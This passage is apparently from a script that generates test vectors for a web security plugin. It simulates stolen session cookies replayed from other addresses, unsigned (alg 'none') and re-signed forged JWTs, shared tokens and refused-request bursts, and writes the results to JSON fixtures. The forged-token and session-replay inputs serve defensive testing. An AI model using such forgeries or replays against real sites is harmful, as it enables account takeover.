        ASKED_BEFORE, ...SEEN_BEFORE, ...[1, 2, 3, 4].map((nth) => [1000, `198.51.103.${nth}`, withThese(FIREFOX_, [], [sid("guest", nth)]), "/"]), [1000, OWN_HOME, withThese(CHROME_, [], as === "kept" ? [sid("ana")] : []), "/"],
        signs(1000, OWN_HOME, CHROME_, "ana", { as, shows: as === "kept" ? [sid("ana")] : [], hands }), ...huntsFrom((at) => roams(60 + at), TOOL_, [sid("ana"), ...hands]), ...looksIn([OWN_HOME, CHROME_, [sid("ana"), ...hands]], [roams(66), TOOL_, [sid("ana"), ...hands]]),
        signs(1000, OWN_HOME, CHROME_, "ana", { as, time: as === "kept" ? 0 : 1, shows: [sid("ana"), ...hands] }), ...looksIn([OWN_HOME, CHROME_, [sid("ana", as === "kept" ? 0 : 1), ...hands]], [roams(61), TOOL_, [sid("ana"), ...hands]], [roams(67), TOOL_, [sid("ana"), ...hands]]),
        signs(1000, OWN_HOME, CHROME_, "ben", { shows: hands }), ...looksIn([OWN_HOME, CHROME_, [sid("ben"), ...hands]]),
    ]]),
    ...[[CHROME_, APP_LOOKS], [TOOL_, TOOL_]].map(([first, second], at) => [`a demo where whoever signs in is given the same (${at})`, [
        ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, roams(50), first, "dora", 5, "token"), [1000, roams(50), { ...first, ...showsIt("dora", 5, "token") }, "/api/orders"], [20_000, roams(51), second, "/x"], inFrom(0, roams(51), second, "dora", 5, "token"),
        ...CLIMBS.map((climbs) => [1000, roams(51), { ...second, ...showsIt("dora", 5, "token") }, climbs]), [1000, roams(50), { ...first, ...showsIt("dora", 5, "token") }, "/api/orders"], [1000, roams(52), { ...FIREFOX_, ...showsIt("dora", 5, "token") }, "/api/orders"],
    ]]),
    ["an office with one browser, where everybody shows the same key and the same choice", [
        ASKED_BEFORE, ...SEEN_BEFORE, ...["ana", "ben"].map((who) => signs(1000, THEIR_OFFICE, { ...CHROME_, "x-api-key": KEY_OF_ALL }, who, { time: 2, shows: [CHOICE] })), ...looksIn([THEIR_OFFICE, { ...CHROME_, "x-api-key": KEY_OF_ALL }, [CHOICE, sid("ana", 2)]]),
        signs(60_000, THEIR_OFFICE, { ...CHROME_, "x-api-key": KEY_OF_ALL }, "eve", { shows: [CHOICE] }), ...huntsFrom(THEIR_OFFICE, { ...CHROME_, "x-api-key": KEY_OF_ALL }, [CHOICE, sid("eve")]),
        ...looksIn(...["ana", "ben", "eve"].map((who) => [THEIR_OFFICE, { ...CHROME_, "x-api-key": KEY_OF_ALL }, [CHOICE, sid(who, who === "eve" ? 0 : 2)]]), [THEIR_OFFICE, { ...CHROME_, "x-api-key": KEY_OF_ALL }, [CHOICE]], [roams(40), { ...FIREFOX_, "x-api-key": KEY_OF_ALL }, [CHOICE]]),
    ]],
    ["a tool that is handed another session with every answer, and somebody beside it", [
        ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, roams(30), TOOL_, "eve"), ...Array.from({ length: 12 }, (_, at) => [1000, roams(30), withThese(TOOL_, [sid("eve", at)], [sid("eve", at + 1)]), "/api/orders"]), ...huntsFrom((at) => roams(31 + at), TOOL_, [sid("eve", 12)]),
        ...looksIn([roams(35), APP_LOOKS, [sid("eve", 12)]], [roams(36), CHROME_, [sid("eve", 9)]], [roams(37), CHROME_, [sid("eve", 1)]], [roams(38), CHROME_, [sid("eve", 40)]]),
    ]],
    ["tokens that somebody has made for others, and one who works with one of them", [
        ASKED_BEFORE, ...SEEN_BEFORE, signs(1000, OWN_HOME, CHROME_, "ana", { as: "token" }), ...["ben", "cleo"].map((who) => [1000, OWN_HOME, { ...CHROME_, authorization: `Bearer ${sessionOf("ana")}`, ...JSON_SENT }, "/api/token", "POST", JSON.stringify({ for: who, email: `${who}@mail.net` })]),
        ...CLIMBS.map((climbs) => [1000, roams(20), { ...TOOL_, ...showsIt("ben", 0, "token") }, climbs]), ...[[OWN_HOME, CHROME_, "ana"], [roams(21), APP_LOOKS, "ben"], [roams(22), TOOL_, "cleo"], [roams(20), TOOL_, "ben"]].map(([from, looks, who]) => [1000, from, { ...looks, ...showsIt(who, 0, "token") }, "/api/orders"]),
    ]],
    ["whoever sits down next at a public computer", [
        ASKED_BEFORE, ...SEEN_BEFORE, signs(1000, THEIR_OFFICE, CHROME_, "eve"), ...huntsFrom(THEIR_OFFICE, CHROME_, [sid("eve")]), [1000, THEIR_OFFICE, withThese(CHROME_, [sid("eve")]), "/x?a=1"],
        ...[[0, "eve", 0], [HOUR + 1000, "eve", 0], [0, "ana", 1]].map(([later, who, time]) => (marks) => [later, THEIR_OFFICE, withThese(CHROME_, [sid(who, time), ...marks.slice(-1)]), "/api/orders"]), (marks) => signs(1000, THEIR_OFFICE, CHROME_, "ana", { time: 1, shows: [sid("eve"), ...marks.slice(-1)] }),
        (marks) => [1000, THEIR_OFFICE, withThese(CHROME_, [sid("ana", 1), ...marks.slice(-1)]), "/api/orders"], (marks) => [1000, roams(10), withThese(CHROME_, [sid("eve"), ...marks.slice(-1)]), "/api/orders"],
    ]],
    ...[["axios/1.7", 1], ["", 4], ["Java/21", 2], ["curl/8.7", 1], ["python-requests/2.32", 1], ["Go-http-client/2.0", 1]].map(([name, many]) => [`${many} with "${name}" who work through their orders`, [
        ASKED_BEFORE, ...SEEN_BEFORE, ...Array.from({ length: many }, (_, at) => inFrom(1000, roams(at), { "user-agent": name }, "ana", at)), ...Array.from({ length: 15 }, (_, at) => [4000, roams(at % many), { "user-agent": name, ...showsIt("ana", at % many) }, `/api/invoices/${3001 + at}`]),
        inFrom(1000, roams(0), { "user-agent": name }, "ana", 9), [1000, roams(0), { "user-agent": name, ...showsIt("ana", 9) }, "/api/invoices/3099"],
    ]]),
    ["a server that signs in itself, and shows that beside the sign-in of each customer", [
        ASKED_BEFORE, ...SEEN_BEFORE, signs(1000, roams(0), TOOL_, "service"), ...["ana", "ben"].map((who) => inFrom(1000, roams(0), TOOL_, who, 3)), ...huntsFrom(roams(1), CHROME_, ["service=" + sessionOf("service"), sid("ana", 3)]), ...looksIn([roams(2), APP_LOOKS, [sid("ana", 3)]], [roams(3), APP_LOOKS, [sid("ben", 3)]], [roams(4), APP_LOOKS, [sid("service")]]),
    ]],
    ["somebody who presses twice, and a password that everybody has who knows it", [
        ASKED_BEFORE, inFrom(1000, OWN_HOME, CHROME_, "ana", 0, "jwt"), inFrom(1000, OWN_HOME, CHROME_, "ana", 0, "jwt"), ...CLIMBS.map((climbs, at) => [1000, roams(at), { ...TOOL_, ...showsIt("ana", 0, "jwt") }, climbs]), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 0, "jwt") }, "/api/orders"],
        [1000, roams(9), { ...TOOL_, ...JSON_SENT }, "/api/login", "POST", '{"password":"right"}'], ...huntsFrom((at) => roams(10 + at), TOOL_, [sid("nobody")]), [1000, roams(15), withThese(CHROME_, [sid("nobody")]), "/x"], [1000, roams(16), { ...withThese(CHROME_, [sid("nobody")]), ...JSON_SENT }, "/api/contact", "POST", "{}"],
    ]],
];
/** Browsers from before browsers said what they are doing, in an office where every computer has the same one: they are told apart by what they are signed in with. */
const EXPLORERS = { "user-agent": EXPLORER, "accept-language": "de-DE" };
const FROM_BEFORE = [
    ["an office with Internet Explorer, where one of them hunts", [
        ASKED_BEFORE, ...SEEN_BEFORE, ...["ana", "ben"].map((who) => signs(1000, THEIR_OFFICE, EXPLORERS, who)), ...looksIn([THEIR_OFFICE, EXPLORERS, [sid("ana")]]), signs(60_000, THEIR_OFFICE, EXPLORERS, "eve"), ...huntsFrom(THEIR_OFFICE, EXPLORERS, [sid("eve")]),
        ...looksIn(...["ana", "ben", "eve", "cleo"].map((who) => [THEIR_OFFICE, EXPLORERS, [sid(who)]]), [THEIR_OFFICE, EXPLORERS, []]), signs(1000, THEIR_OFFICE, EXPLORERS, "dora"), ...looksIn([THEIR_OFFICE, EXPLORERS, [sid("dora")]]),
    ]],
    ["the same office, where the one who hunts is signed in to nothing", [
        ASKED_BEFORE, ...SEEN_BEFORE, signs(1000, THEIR_OFFICE, EXPLORERS, "ana"), ...huntsFrom(THEIR_OFFICE, EXPLORERS, []), ...looksIn([THEIR_OFFICE, EXPLORERS, [sid("ana")]], [THEIR_OFFICE, EXPLORERS, []], [THEIR_OFFICE, EXPLORERS, [sid("ben")]]), signs(1000, THEIR_OFFICE, EXPLORERS, "ben", { time: 3 }), ...looksIn([THEIR_OFFICE, EXPLORERS, [sid("ben", 3)]]),
    ]],
];
/** Whoever the website has refused too often is only held lightly: a sign-in that is right lets them go, whichever way it comes. */
const REFUSED_OFTEN = [ASKED_BEFORE, ...SEEN_BEFORE, ...Array.from({ length: 16 }, (_, at) => [1000, THEIR_OFFICE, CHROME_, `/api/${word(at)}-gone`])];
const REFUSED_LIGHTLY = [
    ...COMES_BY.map((comes, at) => [`whoever the website refused too often comes back from signing in elsewhere (${at})`, [...REFUSED_OFTEN, [1000, THEIR_OFFICE, CHROME_, "/x"], comes(1000, THEIR_OFFICE, "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]], [THEIR_OFFICE, CHROME_, []])]]),
    ...COMES_BY.map((comes, at) => [`with something made up they do not (${at})`, [...REFUSED_OFTEN, [1000, THEIR_OFFICE, CHROME_, "/x"], ...["", "x", "nobody"].map((who) => comes(1000, THEIR_OFFICE, who).map((part) => (typeof part === "string" ? part.replace("right-of-", "made-up-") : part))), [1000, THEIR_OFFICE, CHROME_, "/x"], comes(1000, THEIR_OFFICE, "ana"), ...looksIn([THEIR_OFFICE, CHROME_, [sid("ana")]])]]),
    ["whoever was caught reads nothing with a word behind an address", [...CAUGHT_THERE, ...["/auth/session?key=aaaaaaaaaa", "/verify?token=aaaaaaaaaaaa", "/api/orders?token=aaaaaaaaaaaa", "/auth/callback?code=right-of-eve"].flatMap((at) => [[], [sid("eve")]].map((shows) => [1000, THEIR_OFFICE, withThese(says("none", "document"), shows), at])), ...looksIn([THEIR_OFFICE, CHROME_, [sid("eve")]])]],
];
/** Whoever comes through Cloudflare Access may have nothing of the website's own: what Access adds tells two of them apart. */
const BY_ACCESS = (who) => ({ ...CHROME_, "cf-access-jwt-assertion": JWT({ sub: who, ...AN_HOUR }) });
const THROUGH_ACCESS = [["two people who are signed in by Cloudflare Access, and what the website refuses one of them", [
    ASKED_BEFORE, ...SEEN_BEFORE, ...["ana", "eve"].flatMap((who) => looksIn([THEIR_OFFICE, BY_ACCESS(who), []])), ...Array.from({ length: 16 }, (_, at) => [1000, THEIR_OFFICE, BY_ACCESS("eve"), `/api/${word(at)}-gone`]), ...["ana", "eve", "ben"].flatMap((who) => looksIn([THEIR_OFFICE, BY_ACCESS(who), []])), ...huntsFrom(THEIR_OFFICE, BY_ACCESS("eve"), []), ...["ana", "eve", "ben"].flatMap((who) => looksIn([THEIR_OFFICE, BY_ACCESS(who), []])),
]]];
/** Somebody makes a login out of one that the website gave them, and shows that (plugin/test/tokens.test.ts). */
const MAKES = [["other words", [{}, { sub: "dora-1" }]], ["no signature", [{ alg: "none" }, { sub: "dora-1" }, ""]], ["another way of signing", [{ alg: "HS512" }, {}]]];
const WITH_TOKENS = [ASKED_BEFORE, ...["ben", "cleo", "dora"].map((who, at) => inFrom(1000, `198.51.101.${11 + at}`, CHROME_, who, 0, "jwt"))];
const showing = (from, looks, ...tokens) => tokens.map((token) => [1000, from, { ...looks, authorization: `Bearer ${token}` }, "/api/orders"]);
const [EVES, BENS] = ["eve", "ben"].map((who) => sessionOf(who, 0, "jwt"));
const NEVER_MADE = [
    ...[TOOL_, { "user-agent": "curl/8.7.1" }].flatMap((looks) => MAKES.map(([what, made]) => [`"${looks["user-agent"]}" with ${what}, and the login that it began with`, [
        ...WITH_TOKENS, inFrom(1000, OWN_HOME, looks, "eve", 0, "jwt"), ...showing(OWN_HOME, looks, EVES, MADE_OF(EVES, ...made), EVES), [1000, OWN_HOME, looks, "/x"], ...showing(roams(70), looks, EVES, BENS), ...showing(roams(71), TOOL_, EVES), ...showing(roams(72), APP_LOOKS, EVES), ...showing(OWN_HOME, CHROME_, EVES, BENS),
    ]])),
    ...[CHROME_, APP_LOOKS].map((looks, at) => [`three made-up logins in a browser or an app (${at})`, [
        ...WITH_TOKENS, inFrom(1000, OWN_HOME, looks, "eve", 0, "jwt"), ...["ana", "ana", "ben", "cleo", "dora"].flatMap((who) => showing(OWN_HOME, looks, MADE_OF(EVES, {}, { sub: `${who}-1` }), EVES)), [1000, OWN_HOME, looks, "/x"], ...showing(OWN_HOME, FIREFOX_, BENS), ...showing(roams(73), looks, EVES, BENS),
    ]]),
    ...["node", "axios/1.7", "python-requests/2.32"].map((name) => [`one of two customers for whom "${name}" asks makes up logins`, [
        ...WITH_TOKENS, ...["eve", "ben"].map((who) => inFrom(1000, roams(74), { "user-agent": name }, who, 0, "jwt")), ...showing(roams(74), { "user-agent": name }, EVES, BENS), ...["ana", "cleo", "dora", "f"].flatMap((who) => showing(roams(74), { "user-agent": name }, MADE_OF(EVES, {}, { sub: `${who}-1` }), BENS)), [1000, roams(74), { "user-agent": name }, "/x"], ...showing(roams(74), { "user-agent": name }, EVES),
    ]]),
    ...[["gives its guests one that is not signed", [1, 2].map((nth) => WRITTEN({ alg: "none" }, { sub: `guest-${nth}`, iat: AN_HOUR.iat }, ""))], ["puts the same signature under everything", ["f", "g", "h"].map((who) => MADE_OF(EVES, {}, { sub: `${who}-1` }))]].map(([what, others], at) => [`a website that ${what}`, [
        ...(at === 0 ? WITH_TOKENS : [ASKED_BEFORE]), ...others.map((token, nth) => [1000, `198.51.102.${nth}`, withThese(CHROME_, [], [`token=${token}`]), "/"]), inFrom(1000, OWN_HOME, TOOL_, "eve", 0, "jwt"), ...showing(OWN_HOME, TOOL_, EVES, MADE_OF(EVES, ...MAKES[at === 0 ? 1 : 0][1]), EVES), [1000, OWN_HOME, TOOL_, "/x"], ...MAKES.flatMap(([, made]) => showing(OWN_HOME, TOOL_, MADE_OF(EVES, ...made), EVES)),
    ]]),
    ["somebody who is given the next one every ten minutes, in every kind of program", [...WITH_TOKENS, ...[CHROME_, APP_LOOKS, TOOL_, { "user-agent": "curl/8.7.1" }].flatMap((looks, at) => Array.from({ length: 8 }, (_, time) => [inFrom(600_000, roams(75 + at), looks, "eve", time, "jwt"), ...showing(roams(75 + at), looks, sessionOf("eve", time, "jwt"))]).flat())]],
];
const SESSIONS = Object.fromEntries([
    ...PEOPLE_BESIDE,
    ...NEVER_MADE,
    ...FROM_BEFORE,
    ...REFUSED_LIGHTLY,
    ...THROUGH_ACCESS,
    ...["cookie", "token", "jwt"].flatMap((as) => [
        [`a program that signed in, from another address each time (${as})`, [ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, roams(90), TOOL_, "eve", 0, as), ...readsOn(TOOL_, showsIt("eve", 0, as))]],
        [`a program that signs in again before every record (${as})`, [ASKED_BEFORE, ...SEEN_BEFORE, ...Array.from({ length: 16 }, (_, at) => [inFrom(1000, roams(200 + at), TOOL_, "eve", at, as, SPELLED[at % 4]), [1000, roams(at), { ...TOOL_, ...showsIt("eve", at, as) }, `/api/invoices/${3001 + at}`]]).flat()]],
        [`a program that was caught with it, and what else shows it (${as})`, [ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, roams(90), TOOL_, "eve", 0, as), ...CLIMBS.map((climbs, at) => [1000, roams(80 + at), { ...TOOL_, ...showsIt("eve", 0, as) }, climbs]), ...readsOn(TOOL_, showsIt("eve", 0, as), 4), ...readsOn(CHROME_, showsIt("eve", 0, as), 2, 20), [1000, roams(30), TOOL_, "/x"], [1000, roams(1), TOOL_, "/x"]]],
        [`a browser that was caught with it, and whoever was signed in beside it before (${as})`, [
            ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, THEIR_OFFICE, CHROME_, "ana", 0, as), [1000, THEIR_OFFICE, { ...CHROME_, ...showsIt("ana", 0, as) }, "/api/orders"], inFrom(1000, THEIR_OFFICE, CHROME_, "eve", 0, as), ...CLIMBS.map((climbs) => [1000, THEIR_OFFICE, { ...CHROME_, ...showsIt("eve", 0, as) }, climbs]),
            [1000, THEIR_OFFICE, { ...CHROME_, ...showsIt("ana", 0, as) }, "/api/orders"], [1000, THEIR_OFFICE, { ...CHROME_, ...showsIt("eve", 0, as) }, "/api/orders"], [1000, THEIR_OFFICE, CHROME_, "/x"], [1000, roams(5), { ...CHROME_, ...showsIt("eve", 0, as) }, "/api/orders"], [1000, roams(6), { ...CHROME_, ...showsIt("ana", 0, as) }, "/api/orders"],
            inFrom(1000, roams(7), CHROME_, "ben", 1, as), [1000, THEIR_OFFICE, { ...CHROME_, ...showsIt("ben", 1, as) }, "/api/orders"], [HOUR + 1000, THEIR_OFFICE, { ...CHROME_, ...showsIt("ben", 1, as) }, "/api/orders"],
        ]],
        [`somebody whose sign-in was stolen, and who signs in anew (${as})`, [
            ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, OWN_HOME, CHROME_, "ana", 0, as), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 0, as) }, "/api/orders"], ...CLIMBS.map((climbs, at) => [1000, roams(80 + at), { ...TOOL_, ...showsIt("ana", 0, as) }, climbs]), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 0, as) }, "/api/orders"],
            inFrom(1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 0, as) }, "ana", 1, as), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 1, as) }, "/api/orders"], [1000, roams(9), { ...TOOL_, ...showsIt("ana", 0, as) }, "/api/orders"],
        ]],
    ]),
    ["somebody whose password was stolen, at home and with a tool of the thief's", [ASKED_BEFORE, ...SEEN_BEFORE, ...Array.from({ length: 13 }, (_, at) => [inFrom(1000, roams(200 + at), TOOL_, "ana", 1 + at), [1000, roams(at), { ...TOOL_, ...showsIt("ana", 1 + at) }, `/api/invoices/${3001 + at}`]]).flat(), inFrom(1000, OWN_HOME, CHROME_, "ana", 40), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 40) }, "/api/orders"]]],
    ["pictures that somebody planted, for a browser that is signed in", [ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, OWN_HOME, CHROME_, "ana"), ...CLIMBS.map((climbs) => [1000, OWN_HOME, { ...says("same-origin", "image"), "sec-fetch-mode": "no-cors", ...showsIt("ana") }, climbs]), ...CLIMBS.map((climbs) => [1000, OWN_HOME, { ...says("cross-site", "document"), ...showsIt("ana") }, climbs]), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana") }, "/api/orders"], [1000, roams(3), { ...CHROME_, ...showsIt("ana") }, "/api/orders"]]],
    ["a token that somebody wrote down in Ana's name, beside their own sign-in", [ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, OWN_HOME, CHROME_, "ana", 0, "jwt"), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 0, "jwt") }, "/api/orders"], inFrom(1000, roams(90), TOOL_, "eve"), ...CLIMBS.map((climbs, at) => [1000, roams(80 + at), { ...TOOL_, cookie: `sid=${sessionOf("eve")}; token=${sessionOf("ana", 0, "jwt").replace(/[^.]*$/, sha256("made up"))}` }, climbs]), [1000, OWN_HOME, { ...CHROME_, ...showsIt("ana", 0, "jwt") }, "/api/orders"], [1000, roams(80), { ...TOOL_, ...showsIt("eve") }, "/api/orders"]]],
    ["what the website refused a program that shows what it is signed in with, and that elsewhere", [ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, roams(90), TOOL_, "eve"), ...Array.from({ length: 12 }, (_, at) => [1000, roams(80), { ...TOOL_, ...showsIt("eve") }, `/api/${word(at)}-gone`]), [1000, roams(80), { ...TOOL_, ...showsIt("eve") }, "/x"], [1000, roams(81), { ...TOOL_, ...showsIt("eve") }, "/api/orders"]]],
    ["what the website refused a program, and what it is signed in with elsewhere", [ASKED_BEFORE, ...SEEN_BEFORE, inFrom(1000, roams(90), TOOL_, "eve"), ...Array.from({ length: 12 }, (_, at) => [1000, roams(80), TOOL_, `/api/${word(at)}-gone`]), [1000, roams(81), { ...TOOL_, ...showsIt("eve") }, "/api/orders"]]],
].map(([name, steps]) => [name, { says: saysSessions, steps, doors: { knows: true } }]));

for (const [name, { says = saysCompany, steps, ...how }] of [...Object.entries(SESSIONS), ...Object.entries(PLAYED), ...Object.entries(COMPANY).map(([name, day]) => [name, { doors: KNOWS, ...day }])]) {
    // What somebody was marked with is only known once it was given.
    const stepOf = (step, marks) => (typeof steps[step] === "function" ? steps[step](marks) : steps[step]);
    days.push(await lived(START + 5000 * 86_400_000, steps.length, (step, marks) => { const one = stepOf(step, marks); return [one[0], name, one.slice(1, 6), one[6]]; }, { says, ...how }));
}
const written = (what) => JSON.stringify(what, (_name, value) => (typeof value === "string" ? value.toWellFormed() : value));
// In two files, and each day a text of its own, opened when it is played: all of them at once take PHP 7.4 most of a gigabyte.
for (const [name, what] of Object.entries({ "vectors.json": { siteKey: SITE_KEY, small }, "vectors-days.json": { texts, days: days.map(written) } })) {
    fs.writeFileSync(path.join(root, "php/test", name), written(what));
}
const all = days.flatMap(({ steps }) => steps);
const by = (whose) => all.filter((step) => step[7] === whose).length;
console.log(`${Object.values(small).reduce((sum, part) => sum + (Array.isArray(part) ? part.length : 1), 0)} small questions, and ${all.length} requests over ${days.length} days, ${by("plugin")} of them answered by the plugin, and what the website answered to ${by("kept")} kept back.`);
